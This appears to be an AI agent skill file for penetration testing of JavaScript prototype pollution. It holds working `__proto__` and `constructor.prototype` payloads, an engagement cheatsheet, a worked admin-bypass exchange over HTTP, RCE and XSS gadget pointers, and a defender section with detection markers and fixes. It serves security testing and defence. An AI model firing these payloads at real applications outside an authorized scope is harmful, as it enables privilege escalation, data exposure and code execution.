---
name: offensive-prototype-pollution
description: JavaScript prototype pollution testing, server-side (Node.js) and client-side. Covers injecting __proto__, constructor.prototype, and bracket-notation keys through JSON bodies, query strings, and recursive merge/clone/path-set sinks to corrupt Object.prototype, then escalating polluted properties into denial of service, property-injection logic bypass, XSS via polluted gadget sinks, and RCE gadget chains in Node (child_process, template options). Includes gadget discovery and framework-specific sinks (lodash merge/set, jQuery extend, Express/qs). Use this when an app merges user JSON into config/options objects, uses deep-merge/clone utilities, or parses nested query parameters. Trigger terms: prototype pollution, __proto__ injection, constructor.prototype, Object.prototype pollution, client-side prototype pollution, gadget chain.
---

# Offensive Prototype Pollution

Prototype pollution abuses JavaScript's prototype chain: if an app copies attacker-controlled keys into an object without filtering `__proto__` / `constructor` / `prototype`, you can write properties onto `Object.prototype` itself. Every object then inherits your injected property, which becomes dangerous when some **gadget** — a later piece of code that reads a property it assumes is absent — picks it up. The pollution is rarely the finish line; the impact comes from chaining it into a gadget for DoS, auth/logic bypass, XSS (client-side), or RCE (server-side Node). The vulnerable primitives are recursive merge, clone, and path-set functions, plus nested query-string parsers.

## Quick Workflow

1. **Find merge/set sinks.** User JSON merged into an options/config object; `lodash.merge/_.set`, `$.extend(true, ...)`, `Object.assign` loops, `qs`/`express` nested params.
2. **Pollute** with `__proto__` via JSON, bracket path, or query string.
3. **Confirm pollution** by reading an injected property back on an unrelated object (`({}).polluted`).
4. **Hunt gadgets** — properties the app later reads with an unsafe default (template engine options, `isAdmin`, `status`, command/arg arrays).
5. **Escalate** to the highest-impact gadget available (DoS → logic bypass → XSS → RCE).
6. **Record the exact key path**; key filtering / null-prototype objects is the fix and the detection key.

## Injecting the Pollution

Three delivery shapes reach a recursive merge/set:

```json
// JSON body merged server-side
{"__proto__": {"polluted": "yes"}}
{"constructor": {"prototype": {"polluted": "yes"}}}
```

```javascript
// Path-set sink (lodash _.set / similar)
_.set(obj, "__proto__.polluted", "yes")
_.set(obj, "constructor.prototype.polluted", "yes")
```

```
// Nested query string (qs / express body parser)
?__proto__[polluted]=yes
?constructor[prototype][polluted]=yes
```

Confirm by reading a fresh object's inherited property:

```javascript
({}).polluted        // "yes"  → Object.prototype is polluted
```

Client-side, pollute via URL/hash parsed by a vulnerable merge and check `Object.prototype.polluted` in the console.

## From Pollution to Impact (Gadgets)

Pollution only matters if a gadget consumes the property.

- **DoS:** pollute a property the runtime reads structurally, or overwrite a function the app calls, throwing globally.
- **Logic / auth bypass:** pollute a flag the app checks with a truthy default — `__proto__[isAdmin]=true`, `__proto__[role]=admin`, `__proto__[authenticated]=true` — so an object that never set it inherits it.
- **Client-side XSS:** pollute a sink a library reads for configuration — common gadgets live in templating/HTML-sanitizer/router options (e.g. a property that becomes an attribute or `srcdoc`, or that disables escaping). Chain to DOM XSS where the gadget writes to the page.
- **Server-side RCE (Node):** pollute options later passed to a sink that spawns processes or compiles templates — e.g. gadgets that inject into `child_process` option objects (`shell`, `env`, `NODE_OPTIONS`), or template-engine compile options that allow code. Treat any plausible RCE gadget as high severity and verify manually within scope.

## Gadget Discovery

- Grep client bundles and server code for reads of rarely-set properties with `||` / `??` defaults, destructuring with defaults, and option objects passed to render/exec/spawn.
- Known gadget sources: template engines, HTML sanitizers, CSP/nonce config, Express/qs, and utility libs. Public gadget catalogs (PortSwigger's client-side and server-side gadget research, and the `proto` tooling by s1r1us/BlackFan) are the fastest way to map a library version to a working gadget.

## Framework-Specific Sinks

The vulnerable primitive is a recursive merge/clone/path-set that copies attacker keys. Per library:

- **lodash:** `_.merge`, `_.mergeWith`, `_.defaultsDeep`, and `_.set`/`_.setWith` (path strings like `"__proto__.x"`). Patched in later versions; version-check the bundle.
- **jQuery:** `$.extend(true, {}, userInput)` (deep extend) — the CVE-2019-11358 sink.
- **Hand-rolled / utility:** `merge-deep`, `deep-extend`, `defaults-deep`, `Object.assign` in a recursive loop, or a config loader that merges user JSON into defaults.
- **Query/body parsers:** `qs` and Express's extended body parser produce nested objects from `__proto__[x]=1`.
- **Server RCE gadgets (Node):** options later passed to `child_process.spawn`/`exec` (polluting `shell`, `env`, `NODE_OPTIONS`), or template engines that read compile options from the prototype (EJS, Pug, Handlebars, Lodash templates). Client XSS gadgets live in sanitizer/templating/router option reads.

## Worked Example

Target: an Express API whose `PATCH /api/settings` deep-merges the JSON body into a server config via `_.merge(config, req.body)`, and a later request path reads `config.isAdmin`.

Pollute the prototype through the merge sink:

```http
PATCH /api/settings HTTP/1.1
Host: target.example
Content-Type: application/json

{"__proto__":{"isAdmin":true}}
```
```http
HTTP/1.1 200 OK

{"status":"settings updated"}
```

The merge walked into `__proto__` and set `isAdmin` on `Object.prototype`. Now any object that never set `isAdmin` inherits `true`. Hit an endpoint that authorizes on that flag:

```http
GET /api/admin/users HTTP/1.1
Host: target.example
Cookie: session=<low-priv user>
```
```http
HTTP/1.1 200 OK

[{"id":1,"email":"admin@target.example","role":"admin"}, ...]
```

A low-privilege session reading the admin user list confirms the polluted flag reached an authorization gadget (the handler checked `req.user.isAdmin`, which inherited `true`). Confirm pollution cleanly with a read-back where available (`({}).isAdmin === true`). Record the polluting request and the privileged response; a DoS or RCE gadget would be higher severity and must be verified manually in scope.

## Detection / Defender View

The polluting keys are unmistakable in request data.

**Request-side markers (attack-payload signal):**
- Literal `__proto__`, `constructor`, or `prototype` as object keys / path segments in JSON bodies, query strings (`__proto__[...]`), or path-set parameters.
- Bracket-notation chains `constructor[prototype][...]`.

**Response-side / behavioral markers (review-tier, effects only):**
- Reflected confirmation that an inherited property is set, mass 500s/DoS after a merge request, or a privilege/flag change following a `__proto__` payload — all bypass-shaped signals for human review, never auto-confirmed.
- For client-side, the gadget's DOM effect (unexpected attribute/script) in the rendered response.

**Defender fix:** reject `__proto__`/`constructor`/`prototype` keys in merge/set, use `Object.create(null)` / `Map` for user-driven key stores, `Object.freeze(Object.prototype)` where feasible, use `JSON.parse` reviver filtering, and upgrade merge/clone libraries to patched versions (e.g. the fixes shipped after CVE-2019-11358 in jQuery and the lodash prototype-pollution advisories).

## Engagement Cheatsheet

| Goal | Payload | Notes |
|---|---|---|
| Pollute (JSON) | `{"__proto__":{"x":"1"}}` | Recursive merge sink |
| Pollute (query) | `?__proto__[x]=1` | qs/express nested parse |
| Pollute (path-set) | `__proto__.x` / `constructor.prototype.x` | lodash `_.set` |
| Confirm | `({}).x === "1"` | Inherited on all objects |
| Logic bypass | `__proto__[isAdmin]=true` | Truthy-default flag |
| XSS gadget | library option → DOM sink | Version-specific |
| RCE gadget (Node) | options → spawn/compile | High severity; scope it |

## Key References

- Olivier Arteau, "Prototype pollution attacks in NodeJS applications" (NorthSec 2018).
- PortSwigger Web Security Academy — client-side and server-side prototype pollution (Gareth Heyes); s1r1us / BlackFan gadget research.
- CVE-2019-11358 (jQuery) and lodash prototype-pollution advisories.
- CWE-1321: Improperly Controlled Modification of Object Prototype Attributes.

---
*Contributed by [Nullifidian](https://github.com/Nullifidian).*
